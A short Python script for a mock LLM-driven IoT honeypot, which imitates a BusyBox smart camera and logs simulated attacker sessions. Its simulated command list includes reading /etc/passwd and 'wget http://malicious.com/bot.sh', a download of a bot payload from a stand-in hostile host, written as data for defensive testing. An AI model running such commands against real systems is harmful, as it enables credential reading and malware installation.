import argparse
import logging
import json
from datetime import datetime

logging.basicConfig(level=logging.INFO, format="%(asctime)s - %(message)s")

class MockLLM:
    """A mock LLM interface. In production, connect this to litellm or Ollama."""
    def __init__(self, profile: str):
        self.profile = profile
        self.system_prompt = f"You are a vulnerable {profile} running BusyBox linux. Respond realistically to bash commands."
    
    def generate_response(self, user_input: str) -> str:
        # Mock logic for demonstration
        if "cat /etc/passwd" in user_input:
            return "root:x:0:0:root:/root:/bin/sh\nadmin:x:1000:1000:admin:/home/admin:/bin/sh"
        elif "uname -a" in user_input:
            return "Linux smart-camera-01 3.18.31 #1 SMP PREEMPT Wed Jan 10 15:20:10 UTC 2018 armv7l GNU/Linux"
        else:
            return f"sh: {user_input.split()[0] if user_input else ''}: command not found"

def run_honeypot(port: int, profile: str):
    llm = MockLLM(profile)
    logging.info(f"Starting LLM IoT Honeypot on port {port} masquerading as {profile}")
    logging.info("Waiting for incoming connections... (Mock Mode)")
    
    # Simulating an attacker interaction
    simulated_commands = ["uname -a", "whoami", "cat /etc/passwd", "wget http://malicious.com/bot.sh"]
    
    for cmd in simulated_commands:
        logging.info(f"[ATTACKER] Executed: {cmd}")
        response = llm.generate_response(cmd)
        logging.info(f"[HONEYPOT] Responded: {response}")
        
        # Log the interaction
        log_entry = {
            "timestamp": datetime.utcnow().isoformat(),
            "attacker_ip": "192.168.1.105",
            "command": cmd,
            "llm_response": response
        }
        with open("attack_log.jsonl", "a") as f:
            f.write(json.dumps(log_entry) + "\n")

if __name__ == "__main__":
    parser = argparse.ArgumentParser(description="LLM IoT Honeypot")
    parser.add_argument("--port", type=int, default=2222, help="Port to listen on")
    parser.add_argument("--device-profile", type=str, default="smart_camera", help="Device to emulate")
    args = parser.parse_args()
    
    run_honeypot(args.port, args.device_profile)
